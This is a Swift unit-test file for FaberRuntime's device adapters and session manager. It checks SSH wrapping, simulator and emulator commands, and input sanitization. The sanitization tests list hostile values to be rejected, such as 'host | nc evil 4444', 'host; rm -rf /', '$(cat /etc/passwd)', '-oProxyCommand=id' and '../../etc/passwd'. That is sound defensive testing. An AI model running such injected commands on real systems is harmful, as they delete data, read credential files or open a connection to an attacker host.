import FaberRuntime
import Foundation
import Testing

// MARK: - Deterministic Mock Command Executor

final class MockCommandExecutor: RuntimeCommandExecutor, @unchecked Sendable {
    private let lock = NSLock()
    private(set) var executedSpecs: [RuntimeCommandSpec] = []
    private let handler: (RuntimeCommandSpec) -> RuntimeCommandOutput

    init(handler: @escaping (RuntimeCommandSpec) -> RuntimeCommandOutput) {
        self.handler = handler
    }

    func execute(_ spec: RuntimeCommandSpec) throws -> RuntimeCommandOutput {
        lock.lock()
        executedSpecs.append(spec)
        lock.unlock()
        return handler(spec)
    }
}

@Suite("FaberRuntime Adapters, Security Sanitization & SessionManager Tests")
struct LiveAdaptersAndManagerTests {
    /// Android operations must observe a real inventory and committed posture.
    private static func foldableFixture(_ spec: RuntimeCommandSpec) -> RuntimeCommandOutput? {
        guard spec.executable == "adb" else { return nil }
        if spec.arguments == ["devices"] { return .init(exitCode: 0, stdoutString: "List of devices attached\nemulator-5554\tdevice\n") }
        if spec.arguments.last == "print-state" { return .init(exitCode: 0, stdoutString: "2\n") }
        if spec.arguments.last == "sys.boot_completed" { return .init(exitCode: 0, stdoutString: "1\n") }
        if spec.arguments.suffix(3) == ["emu", "avd", "name"] { return .init(exitCode: 0, stdoutString: "Fold\nOK\n") }
        return nil
    }

    // MARK: - Security & SSH Wrapping

    @Test("SSHCommandBuilder rejects option injection and shell metacharacters")
    func remoteHostSanitization() {
        let maliciousHosts = [
            "-oProxyCommand=id",
            "host; rm -rf /",
            "host && whoami",
            "host$(cat /etc/passwd)",
            "host`id`",
            "host | nc evil 4444",
            "host\nnewline",
            "",
        ]
        for bad in maliciousHosts {
            #expect(throws: LiveRuntimeError.self) {
                _ = try RuntimeInputSanitizer.validateRemoteHost(bad)
            }
        }

        let valid = try? RuntimeInputSanitizer.validateRemoteHost("runner-02.local")
        #expect(valid == "runner-02.local")
    }

    @Test("SSHCommandBuilder wraps remote commands with BatchMode=yes and strict POSIX single quoting")
    func sshCommandWrapping() throws {
        let local = RuntimeCommandSpec(
            executable: "xcrun",
            arguments: ["simctl", "openurl", "booted", "gravitas://chat/O'Brien?q=1"]
        )
        let wrapped = try SSHCommandBuilder.wrap(local, host: "build-mini")
        #expect(wrapped.executable == "/usr/bin/ssh")
        #expect(wrapped.arguments.prefix(12) == [
            "-o", "BatchMode=yes",
            "-o", "ConnectTimeout=8",
            "-o", "ControlMaster=auto",
            "-o", "ControlPersist=2m",
            "-o", "ControlPath=\(SSHCommandBuilder.controlPathTemplate)",
            "--", "build-mini",
        ])
        let remoteCmd = wrapped.arguments[12]
        #expect(remoteCmd.contains("'xcrun'"))
        #expect(remoteCmd.contains("'gravitas://chat/O'\\''Brien?q=1'"))
    }

    // MARK: - Tier 1 Adapter Command Construction

    @Test("WebLiveAdapter constructs safe Playwright node argv payload with theme & viewport and SSH wrapping")
    func webAdapterCommandBuilder() throws {
        let adapter = WebLiveAdapter(executor: MockCommandExecutor { _ in RuntimeCommandOutput(exitCode: 0) })
        let local = try adapter.buildPlaywrightActionCommand(
            url: "http://127.0.0.1:5173/settings?theme=dark",
            theme: .dark,
            viewportWidth: 841,
            viewportHeight: 841,
            actionPayload: ["kind": "tap", "target": "#save-btn"],
            outputPath: "/tmp/shot.png",
            host: nil
        )
        #expect(local.executable == "node")
        #expect(local.arguments.count == 3)
        #expect(local.arguments[0] == "-e")
        #expect(local.arguments[1].contains("JSON.parse(process.argv[1])"))

        let payloadData = Data(local.arguments[2].utf8)
        let decoded = try JSONSerialization.jsonObject(with: payloadData) as? [String: Any]
        #expect(decoded?["colorScheme"] as? String == "dark")
        #expect(decoded?["outputPath"] as? String == "/tmp/shot.png")
        let viewport = decoded?["viewport"] as? [String: Int]
        #expect(viewport?["width"] == 841)
        #expect(viewport?["height"] == 841)

        let remote = try adapter.buildPlaywrightActionCommand(
            url: "http://127.0.0.1:5173/home",
            theme: .light,
            viewportWidth: 1440,
            viewportHeight: 900,
            actionPayload: ["kind": "navigate"],
            outputPath: nil,
            host: "remote-mini"
        )
        #expect(remote.executable == "/usr/bin/ssh")
        #expect(remote.arguments.contains("remote-mini"))
    }

    @Test("IOSLiveAdapter builds simctl appearance, openurl, screenshot, idb input, and remote SSH commands")
    func iosAdapterCommandBuilders() throws {
        let adapter = IOSLiveAdapter(executor: MockCommandExecutor { _ in RuntimeCommandOutput(exitCode: 0) })

        let appearance = try adapter.buildAppearanceCommand(device: "booted", theme: .dark, host: nil)
        #expect(appearance.executable == "xcrun")
        #expect(appearance.arguments == ["simctl", "ui", "booted", "appearance", "dark"])

        let openURL = try adapter.buildOpenURLCommand(device: "1234-ABCD", url: "gravitas://settings", host: "remote-mini")
        #expect(openURL.executable == "/usr/bin/ssh")
        #expect(openURL.arguments.last?.contains("'simctl' 'openurl' '1234-ABCD' 'gravitas://settings'") == true)

        let tap = try adapter.buildIDBInputCommand(device: "1234-ABCD", action: .tap(x: 120.4, y: 340.6, target: nil), host: nil)
        #expect(tap.executable == "idb")
        #expect(tap.arguments == ["ui", "tap", "120", "341", "--udid", "1234-ABCD"])

        let shot = try adapter.buildScreenshotCommand(device: "booted", outputPath: "-", host: "remote-mini")
        #expect(shot.executable == "/usr/bin/ssh")
        #expect(shot.arguments.last?.contains("'screenshot' '-'") == true)
    }

    @Test("AndroidLiveAdapter builds deep-link, dark mode, foldable posture, escaped text input, and screencap commands")
    func androidAdapterCommandBuilders() throws {
        let adapter = AndroidLiveAdapter(executor: MockCommandExecutor { _ in RuntimeCommandOutput(exitCode: 0) })

        let nav = try adapter.buildDeepLinkCommand(device: "emulator-5554", url: "mochie://home?theme=dark", host: nil)
        #expect(nav.executable == "adb")
        #expect(nav.arguments == ["-s", "emulator-5554", "shell", "am", "start", "-W", "-a", "android.intent.action.VIEW", "-d", "mochie://home?theme=dark"])

        let dark = try adapter.buildThemeCommand(device: "emulator-5554", theme: .dark, host: nil)
        #expect(dark.arguments == ["-s", "emulator-5554", "shell", "cmd", "uimode", "night", "yes"])

        let unfolded = try adapter.buildPostureCommand(device: "emulator-5554", posture: .unfolded, host: "remote-mini")
        #expect(unfolded.executable == "/usr/bin/ssh")
        #expect(unfolded.arguments.last?.contains("'cmd' 'device_state' 'state' '2'") == true)

        let halfOpen = try adapter.buildPostureCommand(device: nil, posture: .halfOpen, host: nil)
        #expect(halfOpen.arguments == ["shell", "cmd", "device_state", "state", "1"])

        let typeCmd = try adapter.buildInputCommand(device: "emulator-5554", action: .type(text: "Hello; world & $HOME", target: nil), host: nil)
        #expect(typeCmd.arguments == ["-s", "emulator-5554", "shell", "input", "text", "Hello\\;%sworld%s\\&%s\\$HOME"])

        let screencap = try adapter.buildScreencapCommand(device: "emulator-5554", host: "remote-mini")
        #expect(screencap.executable == "/usr/bin/ssh")
        #expect(screencap.arguments.last?.contains("'exec-out' 'screencap' '-p'") == true)
    }

    // MARK: - LiveSessionManager Orchestration

    @Test("LiveSessionManager orchestrates status, start, route, posture, captureMatrix, flow, and stop")
    func sessionManagerEndToEndOrchestration() throws {
        let fakePNG = Data(base64Encoded: "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII=")!
        let mock = MockCommandExecutor { spec in
            if let output = Self.foldableFixture(spec) { return output }
            if spec.executable == "which" {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "/usr/local/bin/\(spec.arguments.first ?? "tool")\n")
            }
            if spec.executable == "adb" && spec.arguments.contains("screencap") {
                return RuntimeCommandOutput(exitCode: 0, stdout: fakePNG, stderr: Data())
            }
            return RuntimeCommandOutput(exitCode: 0, stdoutString: "ok\n")
        }

        let tmp = FileManager.default.temporaryDirectory
            .appendingPathComponent("faber-mgr-\(UUID().uuidString)", isDirectory: true)
        defer { try? FileManager.default.removeItem(at: tmp) }
        let sessionsFile = tmp.appendingPathComponent("sessions.json")
        let outDir = tmp.appendingPathComponent("captures", isDirectory: true)

        let manager = LiveSessionManager(executor: mock, sessionsFileURL: sessionsFile)

        // 1. Status across all 7 platforms
        let status = try manager.status()
        #expect(status.capabilities.count == 7)
        let implementedPlatforms = Set(status.capabilities.filter(\.implemented).map(\.platform))
        #expect(implementedPlatforms == Set(LivePlatform.allCases))

        // 2. Start Android foldable session
        let session = try manager.start(
            platform: .android,
            options: LiveStartOptions(device: "emulator-5554", posture: .unfolded)
        )
        #expect(session.platform == .android)
        #expect(session.posture == .unfolded)
        #expect(manager.activeSession(for: .android)?.sessionId == session.sessionId)

        // 3. Navigate & capture matrix
        let manifest = RouteManifest.starter(app: "Gravitas", deepLinkScheme: "gravitas")
        let matrix = try manager.captureMatrix(
            manifest: manifest,
            routeSelector: "home",
            platforms: [.android],
            themes: [.light, .dark],
            fixture: "Populated",
            outputDirectory: outDir
        )
        #expect(matrix.ok)
        #expect(matrix.captures.count == 2)
        #expect(matrix.captures.allSatisfy { $0.bytes == fakePNG.count })

        // 4. Run declarative flow with explicit observed layout evidence
        let flowReport = try manager.runFlow(
            manifest: manifest,
            flowId: "foldable-posture-check",
            platform: .android,
            outputDirectory: outDir,
            assertionFacts: ["observedLayout": "two-pane"]
        )
        #expect(flowReport.ok)
        #expect(flowReport.steps.count == 1)
        #expect(flowReport.steps[0].action == "posture")

        // 5. Stop session
        let stopReceipt = try manager.stop(platform: .android)
        #expect(stopReceipt.ok)
        #expect(manager.activeSession(for: .android) == nil)
    }

    // MARK: - Tier 3 Adapters (HarmonyOS NEXT & Windows 11)

    @Test("HarmonyOSLiveAdapter builds DevEco headless emulator, hdc deep-link, uitest uiInput, dark mode, snapshot_display, and SSH commands")
    func harmonyAdapterCommandBuildersAndLifecycle() throws {
        let fakePNG = Data([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A])
        final class Boot: @unchecked Sendable { var port: String? }
        let boot = Boot()
        let mock = MockCommandExecutor { spec in
            if spec.arguments == ["-version"] { return .init(exitCode: 0, stdoutString: "HarmonyOS Emulator 6.1.1") }
            if spec.executable == "/bin/sh", let script = spec.arguments.last,
               let port = script.firstMatch(of: /-hdcPort ([0-9]+)/) { boot.port = String(port.1) }
            if spec.arguments.last == "DisplayManagerService" { return .init(exitCode: 0, stdoutString: " -y  |switch to expand status") }
            if spec.arguments.contains(where: { $0.contains("__FABER_RC__=") }) {
                return .init(exitCode: 0, stdoutString: "FoldStatus: EXPAND\n__FABER_RC__=0\n")
            }
            if spec.arguments.contains("hidumper") { return .init(exitCode: 0, stdoutString: "FoldStatus: EXPAND") }
            if spec.executable == "which" {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "/opt/deveco/bin/\(spec.arguments.first ?? "hdc")\n")
            }
            if spec.executable == "hdc" && spec.arguments.contains("cat") {
                return RuntimeCommandOutput(exitCode: 0, stdout: fakePNG, stderr: Data())
            }
            if spec.executable == "hdc" && spec.arguments == ["list", "targets"] {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: boot.port.map { "127.0.0.1:\($0)\n" } ?? "127.0.0.1:5555\n")
            }
            if spec.executable == "Emulator" && spec.arguments == ["-list"] {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "Huawei_Mate_XT\n")
            }
            if spec.executable == "hdc" && spec.arguments.contains("aa") {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "start ability successfully.\n")
            }
            return RuntimeCommandOutput(exitCode: 0, stdoutString: "ok\n")
        }

        let adapter = HarmonyOSLiveAdapter(executor: mock)
        #expect(adapter.isImplemented)

        let cap = adapter.probe(host: nil)
        #expect(cap.platform == .harmony)
        #expect(cap.implemented)
        #expect(cap.available)
        #expect(cap.devices.contains("127.0.0.1:5555"))
        #expect(cap.devices.contains("emulator:Huawei_Mate_XT"))

        let startCmd = try adapter.buildStartEmulatorCommand(emulatorName: "Huawei_Mate_XT", host: "build-mini")
        #expect(startCmd.executable == "/usr/bin/ssh")
        #expect(startCmd.arguments.last?.contains("nohup Emulator -start") == true)
        #expect(startCmd.arguments.last?.contains("Huawei_Mate_XT") == true)
        #expect(startCmd.arguments.last?.contains("-headLess") == false)
        #expect(startCmd.arguments.last?.contains("-streamOutput") == false)

        let localStartCmd = try adapter.buildStartEmulatorCommand(emulatorName: "HarmonyOS_Phone", host: nil)
        #expect(localStartCmd.executable == "/bin/sh")
        #expect(localStartCmd.arguments == ["-c", "nohup Emulator -start 'HarmonyOS_Phone' >/dev/null 2>&1 </dev/null &"])

        let navCmd = try adapter.buildDeepLinkCommand(target: "127.0.0.1:5555", url: "gravitas://chat/thread", host: nil)
        #expect(navCmd.executable == "hdc")
        #expect(navCmd.arguments == ["-t", "127.0.0.1:5555", "shell", "aa", "start", "-U", "gravitas://chat/thread"])

        let clickCmd = try adapter.buildInputCommand(target: "127.0.0.1:5555", action: .tap(x: 200, y: 400, target: nil), host: nil)
        #expect(clickCmd.arguments == ["-t", "127.0.0.1:5555", "shell", "uitest", "uiInput", "click", "200", "400"])

        let textCmd = try adapter.buildInputCommand(target: nil, action: .type(text: "Hello Harmony", target: nil), host: "build-mini")
        #expect(textCmd.executable == "/usr/bin/ssh")
        #expect(textCmd.arguments.last?.contains("'uitest' 'uiInput' 'inputText' '0' '0' ''\\''Hello Harmony'\\'''") == true)

        let darkCmd = try adapter.buildThemeCommand(target: nil, theme: .dark, host: nil)
        #expect(darkCmd.arguments == ["shell", "param", "set", "persist.sys.darkmode", "dark"])

        let snapCmd = try adapter.buildSnapshotCommand(target: nil, remotePath: "/data/local/tmp/cap.png", host: nil)
        #expect(snapCmd.arguments == ["shell", "uitest", "screenCap", "-p", "/data/local/tmp/cap.png"])

        // Full lifecycle through adapter
        let session = try adapter.start(options: LiveStartOptions(device: "Huawei_Mate_XT", posture: .unfolded))
        #expect(session.platform == .harmony)
        #expect(session.status == "running")
        let port = try #require(boot.port)
        #expect(session.device == "127.0.0.1:\(port)")
        #expect(session.metadata["target"] == session.device)
        #expect(session.metadata["emulatorName"] == "Huawei_Mate_XT")

        let route = RouteManifest.gravitasStarter().route(id: "chat-populated")!
        let navReceipt = try adapter.navigate(route: route, deepLink: route.deepLink, fixture: "Populated", theme: .dark, session: session)
        #expect(navReceipt.ok)
        #expect(navReceipt.commands.count == 2)

        let tmp = FileManager.default.temporaryDirectory.appendingPathComponent("harmony-shot-\(UUID().uuidString).png")
        defer { try? FileManager.default.removeItem(at: tmp) }
        let capReceipt = try adapter.capture(outputPath: tmp.path, session: session)
        #expect(capReceipt.ok)
        #expect(capReceipt.bytes == fakePNG.count)

        let stopReceipt = try adapter.stop(sessionId: session.sessionId, host: nil)
        #expect(stopReceipt.ok)

        // With bundleId metadata, HarmonyOS route navigation passes -a EntryAbility -b <bundle> -U <uri>.
        let bundledCmd = try adapter.buildDeepLinkCommand(
            target: "127.0.0.1:5555",
            url: "claviger://vault",
            host: nil,
            bundleId: "com.lixiaolai.claviger"
        )
        #expect(bundledCmd.arguments == [
            "-t", "127.0.0.1:5555", "shell", "aa", "start",
            "-a", "EntryAbility", "-b", "com.lixiaolai.claviger", "-U", "claviger://vault",
        ])

        // Exit-0 stdout error or NO_OP/empty output from `aa start` must fail closed.
        for badOutput in [
            "error: failed to start ability. bundle not found.\n",
            "NO_OP\n",
            "",
        ] {
            final class SeenAA: @unchecked Sendable { var count = 0 }
            let seen = SeenAA()
            let failAdapter = HarmonyOSLiveAdapter(executor: MockCommandExecutor { spec in
                if spec.arguments.contains("targets") {
                    return RuntimeCommandOutput(exitCode: 0, stdoutString: "127.0.0.1:5555\n")
                }
                if spec.arguments.contains("aa") {
                    seen.count += 1
                    return RuntimeCommandOutput(exitCode: 0, stdoutString: badOutput)
                }
                return RuntimeCommandOutput(exitCode: 0)
            })
            let bundledSession = LiveSession(
                sessionId: "harmony-bundled",
                platform: .harmony,
                device: "127.0.0.1:5555",
                posture: .phone,
                host: "local",
                status: "running",
                startedAt: "",
                metadata: ["bundleId": "com.lixiaolai.claviger"]
            )
            do {
                _ = try failAdapter.navigate(route: route, deepLink: "claviger://vault", fixture: nil, theme: nil, session: bundledSession)
                Issue.record("Expected HarmonyOS navigation to fail closed for output '\(badOutput)'")
            } catch let error as LiveRuntimeError {
                #expect(seen.count == 1)
                if badOutput.contains("bundle not found") {
                    if case .unavailable = error {} else { Issue.record("Expected .unavailable, got \(error)") }
                } else {
                    if case .commandFailed = error {} else { Issue.record("Expected .commandFailed, got \(error)") }
                }
            }
        }
    }

    @Test("WindowsLiveAdapter builds SSH PowerShell EncodedCommand invocations for faber-win-agent.ps1 lifecycle")
    func windowsAdapterCommandBuildersAndLifecycle() throws {
        let fakePNG = Data([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, 0x00, 0x00, 0x00, 0x0D])
        let healthJSON = """
        {"ok":true,"agentVersion":"1.0.0","osVersion":"Microsoft Windows NT 10.0.26100.0","arch":"ARM64","dpiScale":1.5,"theme":"dark","dotnetVersion":"4.0.30319.42000","powershellVersion":"5.1.26100.0","hostname":"WIN11-ARM64"}
        """
        let mock = MockCommandExecutor { spec in
            if let lastArg = spec.arguments.last,
               let range = lastArg.range(of: "-EncodedCommand ") {
                let encoded = String(lastArg[range.upperBound...])
                let decoded = WindowsLiveAdapter.decodePowerShellCommand(encoded) ?? ""
                if let ack = windowsLifecycleAck(decoded) { return ack }
                if decoded.contains("'health'") {
                    return RuntimeCommandOutput(exitCode: 0, stdoutString: healthJSON)
                }
                if decoded.contains("'capture'") {
                    return RuntimeCommandOutput(exitCode: 0, stdoutString: fakePNG.base64EncodedString() + "\r\n")
                }
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "{\"ok\":true}\n")
            }
            if spec.executable == "pwsh",
               let idx = spec.arguments.firstIndex(of: "-EncodedCommand"),
               idx + 1 < spec.arguments.count {
                let decoded = WindowsLiveAdapter.decodePowerShellCommand(spec.arguments[idx + 1]) ?? ""
                if let ack = windowsLifecycleAck(decoded) { return ack }
                if decoded.contains("'health'") {
                    return RuntimeCommandOutput(exitCode: 0, stdoutString: healthJSON)
                }
                if decoded.contains("'capture'") {
                    return RuntimeCommandOutput(exitCode: 0, stdoutString: fakePNG.base64EncodedString() + "\r\n")
                }
            }
            return RuntimeCommandOutput(exitCode: 0, stdoutString: "{\"ok\":true}\n")
        }

        let adapter = WindowsLiveAdapter(executor: mock)
        #expect(adapter.isImplemented)

        let cap = adapter.probe(host: "win11-node")
        #expect(cap.platform == .windows)
        #expect(cap.implemented)
        #expect(cap.available)
        #expect(cap.devices == ["WIN11-ARM64"])

        let rdpCmd = try adapter.buildFreeRDPCommand(targetHost: "win11-node", width: 1440, height: 900)
        #expect(rdpCmd.executable == "xfreerdp")
        #expect(rdpCmd.arguments.contains("/v:win11-node"))
        #expect(rdpCmd.arguments.contains("/size:1440x900"))

        let navCmd = try adapter.buildNavigateCommand(url: "gravitas://settings", fixture: "Populated", host: "win11-node")
        #expect(navCmd.executable == "/usr/bin/ssh")
        #expect(navCmd.arguments.contains("BatchMode=yes"))
        let navEncoded = try #require(navCmd.arguments.last?.components(separatedBy: "-EncodedCommand ").last)
        let navDecoded = try #require(WindowsLiveAdapter.decodePowerShellCommand(navEncoded))
        #expect(navDecoded.contains("'open' 'gravitas://settings' '--fixture' 'Populated'"))

        let themeCmd = try adapter.buildThemeCommand(theme: .dark, host: "win11-node")
        let themeEncoded = try #require(themeCmd.arguments.last?.components(separatedBy: "-EncodedCommand ").last)
        #expect(WindowsLiveAdapter.decodePowerShellCommand(themeEncoded)?.contains("'theme' 'dark'") == true)

        let clickCmd = try adapter.buildInputCommand(action: .tap(x: nil, y: nil, target: "ComposerSendButton"), host: nil)
        #expect(clickCmd.executable == "pwsh")
        let clickDecoded = try #require(WindowsLiveAdapter.decodePowerShellCommand(clickCmd.arguments.last ?? ""))
        #expect(clickDecoded.contains("'tap' '--target' 'ComposerSendButton'"))

        let capCmd = try adapter.buildCaptureCommand(host: "win11-node")
        #expect(capCmd.executable == "/usr/bin/ssh")
        let capEncoded = try #require(capCmd.arguments.last?.components(separatedBy: "-EncodedCommand ").last)
        #expect(WindowsLiveAdapter.decodePowerShellCommand(capEncoded)?.contains("'capture' '--base64'") == true)

        // Full lifecycle through adapter
        let session = try adapter.start(options: LiveStartOptions(posture: .desktop, host: "win11-node"))
        #expect(session.platform == .windows)
        #expect(session.host == "win11-node")
        #expect(session.status == "running")
        #expect(session.metadata["agent"] == "faber-win-agent.ps1")

        let route = RouteManifest.gravitasStarter().route(id: "settings-hub")!
        let navReceipt = try adapter.navigate(route: route, deepLink: route.deepLink, fixture: "Populated", theme: .light, session: session)
        #expect(navReceipt.ok)
        #expect(navReceipt.commands.count == 2)

        let tmp = FileManager.default.temporaryDirectory.appendingPathComponent("windows-shot-\(UUID().uuidString).png")
        defer { try? FileManager.default.removeItem(at: tmp) }
        let capReceipt = try adapter.capture(outputPath: tmp.path, session: session)
        #expect(capReceipt.ok)
        #expect(capReceipt.bytes == fakePNG.count)

        let stopReceipt = try adapter.stop(sessionId: session.sessionId, host: "win11-node")
        #expect(stopReceipt.ok)
    }

    @Test("examples/gravitas.routes.json validates cleanly with 12 routes, 4 flows, and matches RouteManifest.gravitasStarter()")
    func gravitasExampleManifestValidates() throws {
        let packageRoot = URL(fileURLWithPath: #filePath)
            .deletingLastPathComponent()
            .deletingLastPathComponent()
            .deletingLastPathComponent()
        let exampleURL = packageRoot.appendingPathComponent("examples/gravitas.routes.json")
        let loaded = try RouteManifest.load(from: exampleURL)
        let validation = RouteValidator.validate(loaded, manifestPath: exampleURL.path)

        #expect(validation.valid)
        #expect(validation.errorCount == 0)
        #expect(loaded.app == "Gravitas")
        #expect(loaded.deepLinkScheme == "gravitas")
        #expect(loaded.routes.count == 12)
        #expect(loaded.flows.count == 4)
        #expect(loaded == RouteManifest.gravitasStarter())
    }

    @Test("Hardened input sanitization blocks option injection, key shell injection, and filename traversal")
    func hardenedInputSanitization() throws {
        // Leading '-' deep link rejected
        #expect(throws: LiveRuntimeError.self) {
            _ = try RuntimeInputSanitizer.validateDeepLink("--open-file=/etc/passwd")
        }

        // Shell metacharacters rejected in Android & HarmonyOS key commands
        let mock = MockCommandExecutor { _ in RuntimeCommandOutput(exitCode: 0) }
        let android = AndroidLiveAdapter(executor: mock)
        let harmony = HarmonyOSLiveAdapter(executor: mock)
        for badKey in ["KEYCODE_HOME; rm -rf /", "-bad", "ENTER && id", "$(whoami)"] {
            #expect(throws: LiveRuntimeError.self) {
                _ = try android.buildInputCommand(device: nil, action: .key(name: badKey), host: nil)
            }
            #expect(throws: LiveRuntimeError.self) {
                _ = try harmony.buildInputCommand(target: nil, action: .key(name: badKey), host: nil)
            }
        }
        let validAndroidKey = try android.buildInputCommand(device: nil, action: .key(name: "KEYCODE_ENTER"), host: nil)
        #expect(validAndroidKey.arguments.last == "KEYCODE_ENTER")

        // Filename component sanitizer is strictly injective and blocks traversal
        let distinctInputs = [
            "Home",
            "home",
            "chat.detail",
            "chat_detail",
            "chat/detail",
            "chat_2e_detail",
            "chat_detail-82e8c537",
            "",
            ".",
            "..",
            "../../etc/passwd",
            String(repeating: "a", count: 200),
        ]
        let encodedOutputs = distinctInputs.map(RuntimeInputSanitizer.sanitizeFilenameComponent)
        #expect(Set(encodedOutputs).count == distinctInputs.count)
        // Distinct even under case-insensitive APFS comparison
        #expect(Set(encodedOutputs.map { $0.lowercased() }).count == distinctInputs.count)
        for out in encodedOutputs {
            #expect(!out.isEmpty && !out.contains("/") && !out.contains("\\") && out != "." && out != "..")
        }
        #expect(RuntimeInputSanitizer.sanitizeFilenameComponent("") == "_empty_")
        #expect(RuntimeInputSanitizer.sanitizeFilenameComponent(String(repeating: "a", count: 200)).hasPrefix("_h_"))

        // Combined long route + fixture filename is bounded to <= 255 UTF-8 bytes without collisions
        let longRoute = String(repeating: "_", count: 80) + "a"
        let longFixture = String(repeating: "_", count: 80) + "b"
        let combinedCandidate = "\(RuntimeInputSanitizer.sanitizeFilenameComponent(longRoute))-android-light-\(RuntimeInputSanitizer.sanitizeFilenameComponent(longFixture)).png"
        #expect(combinedCandidate.utf8.count > 255)
        let bounded1 = RuntimeInputSanitizer.boundedFilename(
            candidate: combinedCandidate,
            canonicalRawComponents: [longRoute, "android", "light", longFixture],
            fileExtension: "png"
        )
        let bounded2 = RuntimeInputSanitizer.boundedFilename(
            candidate: combinedCandidate,
            canonicalRawComponents: [longRoute, "android", "dark", longFixture],
            fileExtension: "png"
        )
        #expect(bounded1.utf8.count <= 255)
        #expect(bounded1.hasPrefix("_fn_") && bounded1.hasSuffix(".png"))
        #expect(bounded1 != bounded2)

        // Capture matrix with both chat.detail and chat_detail writes two distinct PNG files
        let fakePNG = Data(base64Encoded: "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII=")!
        let capMock = MockCommandExecutor { spec in
            if let output = Self.foldableFixture(spec) { return output }
            if spec.executable == "adb" && spec.arguments.contains("screencap") {
                return RuntimeCommandOutput(exitCode: 0, stdout: fakePNG, stderr: Data())
            }
            return RuntimeCommandOutput(exitCode: 0, stdoutString: "ok\n")
        }
        let tmpDir = FileManager.default.temporaryDirectory
            .appendingPathComponent("faber-collision-\(UUID().uuidString)", isDirectory: true)
        defer { try? FileManager.default.removeItem(at: tmpDir) }
        let collisionManager = LiveSessionManager(
            executor: capMock,
            sessionsFileURL: tmpDir.appendingPathComponent("sessions.json")
        )
        let collisionManifest = RouteManifest(
            app: "CollisionTest",
            deepLinkScheme: "ctest",
            routes: [
                RouteDefinition(id: "chat.detail", title: "Dot", group: "Chat", deepLink: "ctest://dot", fixtures: [], platforms: [.android]),
                RouteDefinition(id: "chat_detail", title: "Underscore", group: "Chat", deepLink: "ctest://under", fixtures: [], platforms: [.android]),
            ]
        )
        let capReport = try collisionManager.captureMatrix(
            manifest: collisionManifest,
            routeSelector: "all",
            platforms: [.android],
            themes: [.light],
            outputDirectory: tmpDir.appendingPathComponent("out", isDirectory: true)
        )
        #expect(capReport.ok)
        #expect(capReport.captures.count == 2)
        #expect(Set(capReport.captures.map(\.outputPath)).count == 2)

        // Interleaved stop() on Android without sessionId must preserve both cross-platform
        // and same-platform replacement sessions started while adapter.stop() is running
        let sessionsFile = tmpDir.appendingPathComponent("interleaved-sessions.json")
        var managerRef: LiveSessionManager?
        var replacementSessionId: String?
        let interleavedMock = MockCommandExecutor { spec in
            if let output = Self.foldableFixture(spec) { return output }
            if spec.executable == "adb" && spec.arguments.contains("kill") {
                _ = try? managerRef?.start(platform: .web)
                replacementSessionId = try? managerRef?.start(platform: .android).sessionId
            }
            return RuntimeCommandOutput(exitCode: 0, stdoutString: "ok\n")
        }
        let interleavedManager = LiveSessionManager(executor: interleavedMock, sessionsFileURL: sessionsFile)
        managerRef = interleavedManager
        let originalAndroid = try interleavedManager.start(platform: .android)
        _ = try interleavedManager.stop(platform: .android)
        #expect(replacementSessionId != nil)
        #expect(replacementSessionId != originalAndroid.sessionId)
        #expect(interleavedManager.activeSession(for: .android)?.sessionId == replacementSessionId)
        #expect(interleavedManager.activeSession(for: .web) != nil)

        // Concurrent stop() during navigate() must not resurrect the stopped session
        let navRaceFile = tmpDir.appendingPathComponent("nav-race-sessions.json")
        var navRaceManagerRef: LiveSessionManager?
        let navRaceMock = MockCommandExecutor { spec in
            if let output = Self.foldableFixture(spec) { return output }
            if spec.executable == "adb" && spec.arguments.contains("start") {
                _ = try? navRaceManagerRef?.stop(platform: .android)
            }
            return RuntimeCommandOutput(exitCode: 0, stdoutString: "ok\n")
        }
        let navRaceManager = LiveSessionManager(executor: navRaceMock, sessionsFileURL: navRaceFile)
        navRaceManagerRef = navRaceManager
        _ = try navRaceManager.start(platform: .android)
        let navRaceManifest = RouteManifest.starter(app: "NavRace", deepLinkScheme: "nr")
        _ = try navRaceManager.navigate(manifest: navRaceManifest, routeId: "home", platform: .android)
        #expect(navRaceManager.activeSession(for: .android) == nil)

        // Newly synthesized ephemeral session IS persisted on first navigate without start(),
        // and stopping that persisted ephemeral session during a second navigate() must NOT resurrect it
        let ephRaceFile = tmpDir.appendingPathComponent("eph-race-sessions.json")
        var ephRaceManagerRef: LiveSessionManager?
        var shouldStopOnNavigate = false
        let ephRaceMock = MockCommandExecutor { spec in
            if let output = Self.foldableFixture(spec) { return output }
            if shouldStopOnNavigate && spec.executable == "adb" && spec.arguments.contains("start") {
                _ = try? ephRaceManagerRef?.stop(platform: .android)
            }
            return RuntimeCommandOutput(exitCode: 0, stdoutString: "ok\n")
        }
        let ephRaceManager = LiveSessionManager(executor: ephRaceMock, sessionsFileURL: ephRaceFile)
        ephRaceManagerRef = ephRaceManager
        _ = try ephRaceManager.navigate(manifest: navRaceManifest, routeId: "home", platform: .android)
        let firstEphId = ephRaceManager.activeSession(for: .android)?.sessionId
        #expect(ephRaceManager.activeSession(for: .android)?.status == "ephemeral")
        shouldStopOnNavigate = true
        _ = try ephRaceManager.navigate(manifest: navRaceManifest, routeId: "settings", platform: .android)
        #expect(ephRaceManager.activeSession(for: .android) == nil)
        shouldStopOnNavigate = false
        _ = try ephRaceManager.navigate(manifest: navRaceManifest, routeId: "home", platform: .android)
        #expect(ephRaceManager.activeSession(for: .android)?.sessionId != firstEphId)

        // Concurrent posture update during navigate() preserves both posture and routeId (field-level merge)
        let mergeRaceFile = tmpDir.appendingPathComponent("merge-race-sessions.json")
        var mergeRaceManagerRef: LiveSessionManager?
        let mergeRaceMock = MockCommandExecutor { spec in
            if let output = Self.foldableFixture(spec) { return output }
            if spec.executable == "adb" && spec.arguments.contains("start") {
                _ = try? mergeRaceManagerRef?.input(platform: .android, action: .posture(.unfolded))
            }
